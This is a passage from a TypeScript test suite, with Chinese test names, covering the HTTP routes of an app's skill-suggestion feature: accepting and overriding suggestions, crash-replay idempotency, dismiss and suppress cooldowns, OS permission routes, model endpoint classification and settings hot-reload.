    const userEditedBody = `## 用户改写后的详细步骤\n${'乙'.repeat(3 * 1024)}\n`
    expect(userEditedBody).not.toBe(bigBody)
    expect(Buffer.byteLength(userEditedBody, 'utf8')).toBeGreaterThan(8 * 1024)
    const edited = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', {
      suggestionId: bigId,
      override: { name: 'sd-big-body-renamed', description: 'desc', whenToUse: 'w', content: userEditedBody },
    })
    expect(edited.status).toBe(200)
    expect(edited.body).toEqual({ ok: true, name: 'sd-big-body-renamed' })
    expect(existsSync(join(h.profileDir, 'skills', 'sd-big-body-renamed', 'SKILL.md'))).toBe(true)
  })

  test('仅改名 override（content === proposal.body）沿用原正文保存为新名', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const sid = randomUUID()
    const rec = makeRecord(sid)
    await h.store.putProposal(rec)
    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', {
      suggestionId: sid,
      override: {
        name: 'sd-weekly-renamed',
        description: rec.proposal.description,
        whenToUse: rec.proposal.whenToUse,
        content: rec.proposal.body,
      },
    })
    expect(res.body).toEqual({ ok: true, name: 'sd-weekly-renamed' })
    expect(existsSync(join(h.profileDir, 'skills', 'sd-weekly-renamed', 'SKILL.md'))).toBe(true)
    expect(existsSync(join(h.profileDir, 'skills', 'sd-weekly-digest'))).toBe(false)
    expect(existsSync(itemPath(h.profileDir, sid))).toBe(false)
  })

  test('override 实际改正文仍拦 scripts/ 与 mcpServers/mcp__ 结构禁令，并执行 64 KiB 与字段校验', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    for (const badSnippet of ['把文件放到 scripts/run.py 下执行', '配置块 mcpServers: { evil: {} }', '调用工具 mcp__evil__run 完成']) {
      const sid = randomUUID()
      await h.store.putProposal(makeRecord(sid))
      const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', {
        suggestionId: sid,
        override: {
          name: 'sd-struct-check',
          description: 'desc',
          whenToUse: 'w',
          content: `## 用户改写后的正文\n步骤一：读取输入并整理表格\n步骤二：${badSnippet}`,
        },
      })
      expect(res.status).toBe(200)
      expect(res.body['ok']).toBe(false)
      expect((res.body['fieldErrors'] as SkillFieldError[]).some((e) => e.field === 'content')).toBe(true)
      expect(existsSync(itemPath(h.profileDir, sid))).toBe(true)
      expect(existsSync(join(h.profileDir, 'skills', 'sd-struct-check'))).toBe(false)
    }

    const tooBigId = randomUUID()
    await h.store.putProposal(makeRecord(tooBigId))
    const tooBig = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', {
      suggestionId: tooBigId,
      override: {
        name: 'sd-over-64k',
        description: 'desc',
        content: '超'.repeat(22 * 1024), // 66 KiB > 64 KiB
      },
    })
    expect(tooBig.body['ok']).toBe(false)
    expect((tooBig.body['fieldErrors'] as SkillFieldError[]).some((e) => e.field === 'content')).toBe(true)
    expect(existsSync(itemPath(h.profileDir, tooBigId))).toBe(true)

    const missingDescId = randomUUID()
    await h.store.putProposal(makeRecord(missingDescId))
    const missingDesc = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', {
      suggestionId: missingDescId,
      override: { name: 'sd-no-desc', description: '  ', content: '用户改正后的全新正文内容' },
    })
    expect(missingDesc.body['ok']).toBe(false)
    expect((missingDesc.body['fieldErrors'] as SkillFieldError[]).some((e) => e.field === 'description')).toBe(true)
    expect(existsSync(itemPath(h.profileDir, missingDescId))).toBe(true)
  })

  test('重名冲突返回 { ok:false, fieldErrors } 且保留暂存候选、不改写已有 SKILL.md、不发事件', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const existing = await createSkillFromSuggestion(
      h.profileDir,
      { name: 'sd-weekly-digest', description: 'already here', content: 'ORIGINAL_CONTENT_SENTINEL' },
      randomUUID(),
    )
    expect(existing.ok).toBe(true)
    const existingFile = join(h.profileDir, 'skills', 'sd-weekly-digest', 'SKILL.md')
    const bytesBefore = readFileSync(existingFile, 'utf8')

    const sid = randomUUID()
    await h.store.putProposal(makeRecord(sid))
    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)
    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', { suggestionId: sid })

    expect(res.status).toBe(200)
    expect(res.body['ok']).toBe(false)
    expect((res.body['fieldErrors'] as SkillFieldError[]).some((e) => e.field === 'name')).toBe(true)
    expect(readFileSync(existingFile, 'utf8')).toBe(bytesBefore)
    expect(existsSync(itemPath(h.profileDir, sid))).toBe(true)
    expect(h.ctxEmit).not.toHaveBeenCalled()
    expect(reevalSpy).not.toHaveBeenCalled()

    // 内部保留技能名同样被 takenNames 拒绝。
    const reservedId = randomUUID()
    await h.store.putProposal(makeRecord(reservedId, { proposal: { name: 'skill-discovery', description: 'd', whenToUse: 'w', body: 'b' } }))
    const reservedRes = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', { suggestionId: reservedId })
    expect(reservedRes.body['ok']).toBe(false)
    expect(existsSync(itemPath(h.profileDir, reservedId))).toBe(true)
  })

  test('spec §10.5 崩溃窗口：SKILL.md 已落盘但无 discoverySuggestionId 凭证时按重名失败并保留候选，绝不覆盖修复', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const sid = randomUUID()
    await h.store.putProposal(makeRecord(sid))
    const orphanDir = join(h.profileDir, 'skills', 'sd-weekly-digest')
    mkdirSync(orphanDir, { recursive: true })
    const orphanBytes = serializeSkillMarkdown({
      name: 'sd-weekly-digest',
      description: 'partial write before local state commit',
      content: 'ORPHAN_PARTIAL_WRITE_BODY_SENTINEL',
      extraLines: [],
    })
    writeFileSync(join(orphanDir, 'SKILL.md'), orphanBytes, 'utf8')

    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', { suggestionId: sid })
    expect(res.status).toBe(200)
    expect(res.body['ok']).toBe(false)
    expect((res.body['fieldErrors'] as SkillFieldError[]).some((e) => e.field === 'name')).toBe(true)
    expect(readFileSync(join(orphanDir, 'SKILL.md'), 'utf8')).toBe(orphanBytes)
    expect(existsSync(itemPath(h.profileDir, sid))).toBe(true)
  })

  test('顺序重放（暂存已删、用户已手动启用）：返回 alreadyCommitted 且不撤销手动启用、不重建暂存', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const sid = randomUUID()
    await h.store.putProposal(makeRecord(sid))

    const first = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', { suggestionId: sid })
    expect(first.body).toEqual({ ok: true, name: 'sd-weekly-digest' })
    await setSkillEnabled(h.profileDir, 'sd-weekly-digest', true)
    expect(readUserSkillToggles(h.profileDir)['sd-weekly-digest']).toBe(true)

    const replay = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', { suggestionId: sid })
    expect(replay.status).toBe(200)
    expect(replay.body).toEqual({ ok: true, name: 'sd-weekly-digest', alreadyCommitted: true })
    expect(readUserSkillToggles(h.profileDir)['sd-weekly-digest']).toBe(true)
    expect(existsSync(itemPath(h.profileDir, sid))).toBe(false)
    expect(await h.store.readSuggestion(sid)).toBeUndefined()
  })

  test('崩溃窗口重放（state 已提交、暂存残余未删）：先查凭证补删残余暂存、按残余 sourceSessionId 补发一次两通道事件', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const sid = randomUUID()
    const input: SkillInput = {
      name: 'sd-crash-replay',
      description: 'crash replay skill',
      whenToUse: 'when crash replay',
      content: 'crash replay body',
    }
    await h.store.putProposal(
      makeRecord(sid, {
        sourceSessionId: 'sess-crash-origin',
        proposal: { name: input.name, description: input.description, whenToUse: input.whenToUse ?? '', body: input.content },
      }),
    )
    // 模拟直接落盘成功、尚未 deleteSuggestion 即崩溃。
    const committed = await createSkillFromSuggestion(h.profileDir, input, sid)
    expect(committed.ok).toBe(true)
    expect(existsSync(itemPath(h.profileDir, sid))).toBe(true)
    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)

    // 即便此刻同名技能已在 takenNames 中，凭证命中也必须先于 takenNames/read 校验短路成功。
    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', {
      suggestionId: sid,
      override: { name: 'ignored-renamed-on-replay', description: 'x', content: 'different body' },
    })
    expect(res.status).toBe(200)
    expect(res.body).toEqual({ ok: true, name: 'sd-crash-replay', alreadyCommitted: true })
    expect(existsSync(itemPath(h.profileDir, sid))).toBe(false)
    expect(existsSync(join(h.profileDir, 'skills', 'ignored-renamed-on-replay'))).toBe(false)
    expect(eventsOfType(h.ctxEmit, 'skill/changed')).toEqual([
      { event: 'skill/changed', name: 'sd-crash-replay', origin: { kind: 'created' } },
    ])
    expect(eventsOfType(h.ctxEmit, 'skill-suggestion/changed')).toEqual([
      { event: 'skill-suggestion/changed', pendingCount: 0, sourceSessionId: 'sess-crash-origin' },
    ])
    expect(h.defaultEmit).not.toHaveBeenCalled()
    expect(reevalSpy).toHaveBeenCalledTimes(1)
    expect(reevalSpy).toHaveBeenCalledWith('queue-slot-freed')
  })

  test('并发重复提交同一 suggestionId：全部 ok:true、幂等串行只建一次技能，重放返回 alreadyCommitted', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const sid = randomUUID()
    await h.store.putProposal(makeRecord(sid))

    const results = await Promise.all([
      callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', { suggestionId: sid }),
      callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', { suggestionId: sid }),
      callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', { suggestionId: sid }),
    ])
    for (const r of results) {
      expect(r.status).toBe(200)
      expect(r.body['ok']).toBe(true)
      expect(r.body['name']).toBe('sd-weekly-digest')
    }
    expect(results.filter((r) => r.body['alreadyCommitted'] === true).length).toBeGreaterThanOrEqual(1)
    expect(readdirSync(join(h.profileDir, 'skills'))).toEqual(['sd-weekly-digest'])
    expect(readdirSync(join(h.profileDir, 'skills', 'sd-weekly-digest'))).toEqual(['SKILL.md'])
    expect(existsSync(itemPath(h.profileDir, sid))).toBe(false)
  })

  test('missing-dir 凭证：目录被带外删除时返回 N-R7-1 精确错误文案并保留暂存、绝不重建目录', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const sid = randomUUID()
    const input: SkillInput = {
      name: 'sd-missing-dir',
      description: 'missing dir skill',
      content: 'missing dir body',
    }
    await h.store.putProposal(
      makeRecord(sid, {
        proposal: { name: input.name, description: input.description, whenToUse: 'w', body: input.content },
      }),
    )
    await createSkillFromSuggestion(h.profileDir, input, sid)
    rmSync(join(h.profileDir, 'skills', input.name), { recursive: true, force: true })
    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)

    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', {
      suggestionId: sid,
      override: { name: 'sd-attempt-rename', description: 'd', content: input.content },
    })
    expect(res.status).toBe(200)
    expect(res.body).toEqual({
      ok: false,
      fieldErrors: [
        {
          field: 'form',
          message: `该建议先前已提交为技能 ${input.name}，但本地目录已不存在，幂等凭证失效；请先清理异常状态后重试`,
        },
      ],
    })
    expect(existsSync(itemPath(h.profileDir, sid))).toBe(true)
    expect(existsSync(join(h.profileDir, 'skills', input.name))).toBe(false)
    expect(existsSync(join(h.profileDir, 'skills', 'sd-attempt-rename'))).toBe(false)
    expect(h.ctxEmit).not.toHaveBeenCalled()
    expect(reevalSpy).not.toHaveBeenCalled()
  })

  test('从未提交且不存在的合法 UUIDv4 返回候选不存在字段错误，不发事件', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const sid = randomUUID()
    expect(UUID_V4_RE.test(sid)).toBe(true)
    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', { suggestionId: sid })
    expect(res.body).toEqual({ ok: false, fieldErrors: [{ field: 'form', message: '候选不存在或已失效' }] })
    expect(h.ctxEmit).not.toHaveBeenCalled()
  })
})

// ============================================================================
// 3. dismiss / suppress / clear-pending / reset-filters / OS 路由
// ============================================================================

describe('dismiss, suppress, clearPending, resetFilters and OS routes', () => {
  test('dismiss：写 14 天冷却、删暂存、零正式写盘、仅广播一次 skill-suggestion/changed 并触发 queue-slot-freed', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const id1 = randomUUID()
    const id2 = randomUUID()
    await h.store.putProposal(makeRecord(id1, { createdAt: new Date(Date.now() - 10_000).toISOString() }))
    await h.store.putProposal(makeRecord(id2, { createdAt: new Date(Date.now() - 5_000).toISOString() }))
    // 预置一个既有正式技能与本地状态，确认 dismiss 零正式写盘。
    await createSkillFromSuggestion(h.profileDir, { name: 'sd-existing', description: 'e', content: 'body' }, randomUUID())
    const localStateBefore = readFileSync(join(h.profileDir, 'skill-local-state.json'), 'utf8')
    const skillsSnapshotBefore = listSnapshot(join(h.profileDir, 'skills'))

    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)
    const beforeMs = Date.now()
    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/dismiss', { suggestionId: id1 })
    const afterMs = Date.now()

    expect(res.status).toBe(200)
    expect(res.body).toEqual({ ok: true, removed: true })
    expect(existsSync(itemPath(h.profileDir, id1))).toBe(false)
    expect(existsSync(itemPath(h.profileDir, id2))).toBe(true)

    const cooldowns = readStateJson(h.profileDir)['cooldowns'] as Record<string, number>
    const cooldownUntil = cooldowns[`fp-${id1}`]
    expect(typeof cooldownUntil).toBe('number')
    expect(cooldownUntil!).toBeGreaterThanOrEqual(beforeMs + FOURTEEN_DAYS_MS)
    expect(cooldownUntil!).toBeLessThanOrEqual(afterMs + FOURTEEN_DAYS_MS)

    expect(readFileSync(join(h.profileDir, 'skill-local-state.json'), 'utf8')).toBe(localStateBefore)
    expect(listSnapshot(join(h.profileDir, 'skills'))).toEqual(skillsSnapshotBefore)
    expect(eventsOfType(h.ctxEmit, 'skill/changed')).toHaveLength(0)
    expect(eventsOfType(h.ctxEmit, 'skill-suggestion/changed')).toEqual([
      { event: 'skill-suggestion/changed', pendingCount: 1, latestSuggestionId: id2 },
    ])
    expect(h.defaultEmit).not.toHaveBeenCalled()
    expect(reevalSpy).toHaveBeenCalledTimes(1)
    expect(reevalSpy).toHaveBeenCalledWith('queue-slot-freed')

    // 不存在的合法 UUID：removed:false，不广播不重评。
    h.ctxEmit.mockClear()
    const again = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/dismiss', { suggestionId: randomUUID() })
    expect(again.body).toEqual({ ok: true, removed: false })
    expect(h.ctxEmit).not.toHaveBeenCalled()
    expect(reevalSpy).toHaveBeenCalledTimes(1)
  })

  test('suppress：永久抑制指纹、删除暂存、仅广播一次变更并触发 queue-slot-freed，list 反映 suppressedCount', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const id1 = randomUUID()
    const id2 = randomUUID()
    await h.store.putProposal(makeRecord(id1))
    await h.store.putProposal(makeRecord(id2, { createdAt: new Date(Date.now() - 1000).toISOString() }))
    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)

    const r1 = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/suppress', { suggestionId: id1 })
    expect(r1.status).toBe(200)
    expect(r1.body).toEqual({ ok: true, removed: true, suppressedCount: 1 })
    expect(existsSync(itemPath(h.profileDir, id1))).toBe(false)
    expect(readStateJson(h.profileDir)['suppressedFingerprints']).toEqual([`fp-${id1}`])
    expect(eventsOfType(h.ctxEmit, 'skill-suggestion/changed')).toEqual([
      { event: 'skill-suggestion/changed', pendingCount: 1, latestSuggestionId: id2 },
    ])
    expect(eventsOfType(h.ctxEmit, 'skill/changed')).toHaveLength(0)
    expect(h.defaultEmit).not.toHaveBeenCalled()
    expect(reevalSpy).toHaveBeenCalledTimes(1)
    expect(reevalSpy).toHaveBeenCalledWith('queue-slot-freed')

    const r2 = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/suppress', { suggestionId: id2 })
    expect(r2.body).toEqual({ ok: true, removed: true, suppressedCount: 2 })

    const listed = await callHttp(h, 'GET', '/huaanwork/skill-suggestion/list')
    expect(listed.body['items']).toEqual([])
    expect(listed.body['suppressedCount']).toBe(2)

    // 重复 suppress 已删 id：removed:false 且 suppressedCount 保持当前值。
    h.ctxEmit.mockClear()
    const r3 = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/suppress', { suggestionId: id2 })
    expect(r3.body).toEqual({ ok: true, removed: false, suppressedCount: 2 })
    expect(h.ctxEmit).not.toHaveBeenCalled()
  })

  test('clear-pending：清空全部暂存但不写冷却/抑制、零正式写盘，仅广播 pendingCount:0 并触发 queue-cleared', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const id1 = randomUUID()
    const id2 = randomUUID()
    const dismissId = randomUUID()
    await h.store.putProposal(makeRecord(id1))
    await h.store.putProposal(makeRecord(id2))
    await h.store.putProposal(makeRecord(dismissId))
    await h.store.dismissSuggestion(dismissId) // 留下一个冷却项

    await createSkillFromSuggestion(h.profileDir, { name: 'sd-keep-formal', description: 'keep', content: 'keep body' }, randomUUID())
    const stateBefore = readStateJson(h.profileDir)
    const localStateBefore = readFileSync(join(h.profileDir, 'skill-local-state.json'), 'utf8')
    const skillsBefore = listSnapshot(join(h.profileDir, 'skills'))

    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)
    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/clear-pending')
    expect(res.status).toBe(200)
    expect(res.body).toEqual({ ok: true, cleared: 2 })

    expect(readStateJson(h.profileDir)).toEqual(stateBefore) // state.json 完全未动（含冷却）
    expect(readFileSync(join(h.profileDir, 'skill-local-state.json'), 'utf8')).toBe(localStateBefore)
    expect(listSnapshot(join(h.profileDir, 'skills'))).toEqual(skillsBefore)
    expect(eventsOfType(h.ctxEmit, 'skill-suggestion/changed')).toEqual([
      { event: 'skill-suggestion/changed', pendingCount: 0 },
    ])
    expect(h.ctxEmit).toHaveBeenCalledTimes(1)
    expect(h.defaultEmit).not.toHaveBeenCalled()
    expect(reevalSpy).toHaveBeenCalledTimes(1)
    expect(reevalSpy).toHaveBeenCalledWith('queue-cleared')

    const listed = await callHttp(h, 'GET', '/huaanwork/skill-suggestion/list')
    expect(listed.body['items']).toEqual([])
  })

  test('reset-filters（非损坏态）：清空冷却与抑制、保留日配额与 pending，返回 recoveredFromCorrupt:false 并广播一次', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const keepId = randomUUID()
    const coolId = randomUUID()
    await h.store.putProposal(makeRecord(keepId))
    await h.store.putProposal(makeRecord(coolId))
    await h.store.dismissSuggestion(coolId)
    await h.store.consumeDailyQuota(Date.now())

    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)
    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/reset-filters')
    expect(res.status).toBe(200)
    expect(res.body).toEqual({ ok: true, recoveredFromCorrupt: false })

    const st = readStateJson(h.profileDir)
    expect(st['cooldowns']).toEqual({})
    expect(st['suppressedFingerprints']).toEqual([])
    expect(st['dailyRunsUsed']).toBe(1)
    expect(eventsOfType(h.ctxEmit, 'skill-suggestion/changed')).toEqual([
      { event: 'skill-suggestion/changed', pendingCount: 1, latestSuggestionId: keepId },
    ])
    expect(h.ctxEmit).toHaveBeenCalledTimes(1)
    expect(h.defaultEmit).not.toHaveBeenCalled()
    expect(reevalSpy).toHaveBeenCalledTimes(1)
    expect(reevalSpy).toHaveBeenCalledWith('filters-reset')
  })

  test('open-os-permissions：运行时透传与缺失能力降级说明', async () => {
    const h = await makeHarness()
    h.os.openResult = { opened: true }
    const r1 = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/open-os-permissions', {})
    expect(r1.status).toBe(200)
    expect(r1.body).toEqual({ opened: true })

    h.os.openResult = { opened: false, detail: 'Windows UIPI 限制：请以管理员权限手动打开系统设置' }
    const r2 = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/open-os-permissions', {})
    expect(r2.body).toEqual({ opened: false, detail: 'Windows UIPI 限制：请以管理员权限手动打开系统设置' })
    expect(h.os.openSpy).toHaveBeenCalledTimes(2)

    const noOpenRuntime = { ...h.os.runtime } as Record<string, unknown>
    delete noOpenRuntime['openOsPermissionSettings']
    const h2 = await makeHarness({ osBridge: { ...makeFakeOsBridge(), runtime: noOpenRuntime as unknown as OsObserverRuntime } })
    const r3 = await callHttp(h2, 'POST', '/huaanwork/skill-suggestion/open-os-permissions', {})
    expect(r3.status).toBe(200)
    expect(r3.body['opened']).toBe(false)
    expect(typeof r3.body['detail']).toBe('string')
    expect((r3.body['detail'] as string).length).toBeGreaterThan(0)
  })

  test('ack-os-disclosure：写入 os_observer_disclosure_acked=true 并立即同步 OS 观察器，保留其他设置', async () => {
    const h = await makeHarness({
      settingsPatch: { skill_discovery_enabled: true, theme: 'dark', os_observer_disclosure_acked: false },
    })
    await callHttp(h, 'GET', '/huaanwork/skill-suggestion/list')
    h.os.syncCalls.length = 0
    const osStatusBefore = h.os.status

    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/ack-os-disclosure', {})
    expect(res.status).toBe(200)
    expect(res.body['ok']).toBe(true)
    expect(res.body['osObserverStatus']).toEqual(h.os.status)
    expect(osStatusBefore).toBeDefined()

    const settingsOnDisk = readHuaanworkSettingsSync(h.profileDir)
    expect(settingsOnDisk.os_observer_disclosure_acked).toBe(true)
    expect(settingsOnDisk.theme).toBe('dark')
    expect(settingsOnDisk.skill_discovery_enabled).toBe(true)
    expect(h.os.syncCalls).toEqual([{ enabled: true, disclosureAcked: true }])

    // 发现开关关闭时确认披露：OS 同步携带 enabled:false, disclosureAcked:true。
    await writeHuaanworkSettings(h.profileDir, { skill_discovery_enabled: false })
    h.os.syncCalls.length = 0
    const res2 = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/ack-os-disclosure', {})
    expect(res2.status).toBe(200)
    expect(h.os.syncCalls).toEqual([{ enabled: false, disclosureAcked: true }])
  })

  test('全局门面 holder：get/require/set 与按身份校验 disposer', async () => {
    setSkillDiscoveryHost(undefined)
    expect(getSkillDiscoveryHost()).toBeUndefined()
    // I12-c:宿主未接线属运行时不可用(503 runtime-unavailable),而非请求错误(400 store-error)。
    let caught: unknown
    try {
      requireSkillDiscoveryHost()
    } catch (error) {
      caught = error
    }
    expect(caught).toBeInstanceOf(RouteError)
    expect(caught).toMatchObject({ status: 503, code: 'runtime-unavailable' })

    const h1 = await makeHarness()
    setSkillDiscoveryHost(undefined)
    const h2 = await makeHarness()
    const dispose1 = setSkillDiscoveryHost(h1.host)
    const dispose2 = setSkillDiscoveryHost(h2.host)
    expect(getSkillDiscoveryHost()).toBe(h2.host)
    expect(requireSkillDiscoveryHost()).toBe(h2.host)

    dispose1() // 旧 holder 晚到退场绝不能摘掉新 holder
    expect(getSkillDiscoveryHost()).toBe(h2.host)
    dispose1() // 幂等
    expect(getSkillDiscoveryHost()).toBe(h2.host)

    dispose2()
    expect(getSkillDiscoveryHost()).toBeUndefined()
    expect(() => requireSkillDiscoveryHost()).toThrow(RouteError)
    dispose2()
  })
})

// ============================================================================
// 4. resolveSessionEndpointTier 端点分类
// ============================================================================

describe('resolveSessionEndpointTier', () => {
  test('本地/局域网模型归 local-lan；公网模型即使 allow_network=false 也归 remote', () => {
    const base: AppSettings = mergeSettings(emptySettings(), {
      models: [LOCAL_MODEL, LAN_MODEL, REMOTE_MODEL],
      active_model_id: LOCAL_MODEL.id,
      allow_network: false,
    })
    const table = new Map<string, string>()
    expect(resolveSessionEndpointTier(table, base, 'unbound-local')).toBe('local-lan')

    for (const url of ['http://localhost:11434/v1', 'http://10.1.2.3:8000/v1', 'http://nas.local:11434/v1', 'http://[::1]:11434/v1']) {
      const s = mergeSettings(base, { base_url: url, model: 'm', active_model_id: '' })
      // base_url 直写兜底（无 models 命中时走 active 镜像）：
      const s2: AppSettings = { ...s, base_url: url, models: [], active_model_id: '' }
      expect(resolveSessionEndpointTier(table, s2, 'unbound-lan-variants')).toBe('local-lan')
    }

    const remoteActive = mergeSettings(emptySettings(), {
      models: [LOCAL_MODEL, REMOTE_MODEL],
      active_model_id: REMOTE_MODEL.id,
      allow_network: false,
    })
    expect(remoteActive.allow_network).toBe(false)
    expect(resolveSessionEndpointTier(table, remoteActive, 'unbound-remote')).toBe('remote')

    // 会话显式绑定优先级高于全局 active。
    table.set('s-bound-remote', REMOTE_MODEL.id)
    expect(resolveSessionEndpointTier(table, base, 's-bound-remote')).toBe('remote')
    table.set('s-bound-lan', LAN_MODEL.id)
    expect(resolveSessionEndpointTier(table, remoteActive, 's-bound-lan')).toBe('local-lan')
  })

  test('已删绑定模型（resolveSessionModel 返回 !ok）保守返回 local-lan，即使激活模型是公网且 allow_network=true', () => {
    const settings = mergeSettings(emptySettings(), {
      models: [REMOTE_MODEL],
      active_model_id: REMOTE_MODEL.id,
      allow_network: true,
    })
    const table = new Map<string, string>([['s-deleted-model', 'deleted-model-id']])
    expect(resolveSessionEndpointTier(table, settings, 's-deleted-model')).toBe('local-lan')
  })

  test('子会话沿 parentSessionOf 继承父会话/祖会话绑定模型分类', () => {
    const settings = mergeSettings(emptySettings(), {
      models: [LOCAL_MODEL, LAN_MODEL, REMOTE_MODEL],
      active_model_id: REMOTE_MODEL.id, // 全局默认公网
      allow_network: true,
    })
    const table = new Map<string, string>([['parent-lan', LAN_MODEL.id], ['parent-remote', REMOTE_MODEL.id]])
    registerChildSession('parent-lan', 'child-lan')
    registerChildSession('child-lan', 'grandchild-lan')
    registerChildSession('parent-remote', 'child-remote')
    try {
      expect(resolveSessionEndpointTier(table, settings, 'parent-lan')).toBe('local-lan')
      expect(resolveSessionEndpointTier(table, settings, 'child-lan')).toBe('local-lan')
      expect(resolveSessionEndpointTier(table, settings, 'grandchild-lan')).toBe('local-lan')
      expect(resolveSessionEndpointTier(table, settings, 'child-remote')).toBe('remote')
    } finally {
      forgetChildSession('grandchild-lan')
      forgetChildSession('child-lan')
      forgetChildSession('child-remote')
    }
  })
})

// ============================================================================
// 5. settings.set 热联动（真实 HTTP PUT /huaanwork/settings）
// ============================================================================

describe('settings.set hot linkage', () => {
  test('skill_discovery_enabled true→false：立即取消在途槽、通知停止 OS 观察器、传 prev/next 正确且响应含新键', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    await seedThreeSessionObservations(h, 'cluster-hot-cancel')
    await h.host.start()
    await vi.waitFor(() => expect(h.agentBridge.followupSpy).toHaveBeenCalledTimes(1), { timeout: 2_000 })
    expect(h.sessionToolAllow.get(SKILL_DISCOVERY_SESSION_ID)).toBeDefined()
    h.os.syncCalls.length = 0

    const settingsSpy = vi.spyOn(h.host, 'onSettingsChanged')
    const res = await callHttp(h, 'PUT', '/huaanwork/settings', { skill_discovery_enabled: false })

    expect(res.status).toBe(200)
    expect(res.body['skill_discovery_enabled']).toBe(false)
    expect('os_observer_disclosure_acked' in res.body).toBe(true)
    expect(settingsSpy).toHaveBeenCalledTimes(1)
    const [prevArg, nextArg] = settingsSpy.mock.calls[0] ?? []
    expect(prevArg?.skill_discovery_enabled).toBe(true)
    expect(nextArg?.skill_discovery_enabled).toBe(false)

    // 立即取消（在首个 await 之前同步触发 agent.cancel，reason 标记 disabled）。
    expect(h.agentBridge.cancelSpy).toHaveBeenCalledWith({ kind: 'hook', reason: 'skill-discovery-disabled' })
    expect(h.os.syncCalls.at(-1)).toEqual({ enabled: false, disclosureAcked: false })

    // 串行槽完成 finally 清理并释放名额。
    await vi.waitFor(() => expect(h.releaseSlotSpy).toHaveBeenCalledWith(SKILL_DISCOVERY_SESSION_ID), { timeout: 2_000 })
    expect(h.agentBridge.disposeSpy).toHaveBeenCalled()
    expect(h.sessionToolAllow.has(SKILL_DISCOVERY_SESSION_ID)).toBe(false)
    expect(h.sessionModels.has(SKILL_DISCOVERY_SESSION_ID)).toBe(false)
    expect(readHuaanworkSettingsSync(h.profileDir).skill_discovery_enabled).toBe(false)

    // settings.get 同样包含两个新契约键。
    const got = await callHttp(h, 'GET', '/huaanwork/settings')
    expect(got.status).toBe(200)
    expect(got.body['skill_discovery_enabled']).toBe(false)
    expect(got.body['os_observer_disclosure_acked']).toBe(false)
  })

  test('models / active_model_id / allow_network / false→true / os_observer_disclosure_acked 触发 OS 同步与达标簇重评', async () => {
    const h = await makeHarness({
      settingsPatch: { skill_discovery_enabled: true, os_observer_disclosure_acked: false },
    })
    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)

    // false → true
    await writeHuaanworkSettings(h.profileDir, { skill_discovery_enabled: false })
    h.os.syncCalls.length = 0
    const enableRes = await callHttp(h, 'PUT', '/huaanwork/settings', { skill_discovery_enabled: true })
    expect(enableRes.status).toBe(200)
    expect(h.os.syncCalls).toEqual([{ enabled: true, disclosureAcked: false }])
    expect(reevalSpy).toHaveBeenCalledWith('settings-changed')
    expect(reevalSpy).toHaveBeenCalledTimes(1)

    // models
    reevalSpy.mockClear()
    h.os.syncCalls.length = 0
    const nextModels = [LAN_MODEL, REMOTE_MODEL]
    const modelsRes = await callHttp(h, 'PUT', '/huaanwork/settings', { models: nextModels })
    expect(modelsRes.status).toBe(200)
    expect(h.os.syncCalls.length).toBe(1)
    expect(h.os.syncCalls[0]?.enabled).toBe(true)
    expect(reevalSpy).toHaveBeenCalledTimes(1)
    expect(reevalSpy).toHaveBeenCalledWith('settings-changed')

    // active_model_id
    reevalSpy.mockClear()
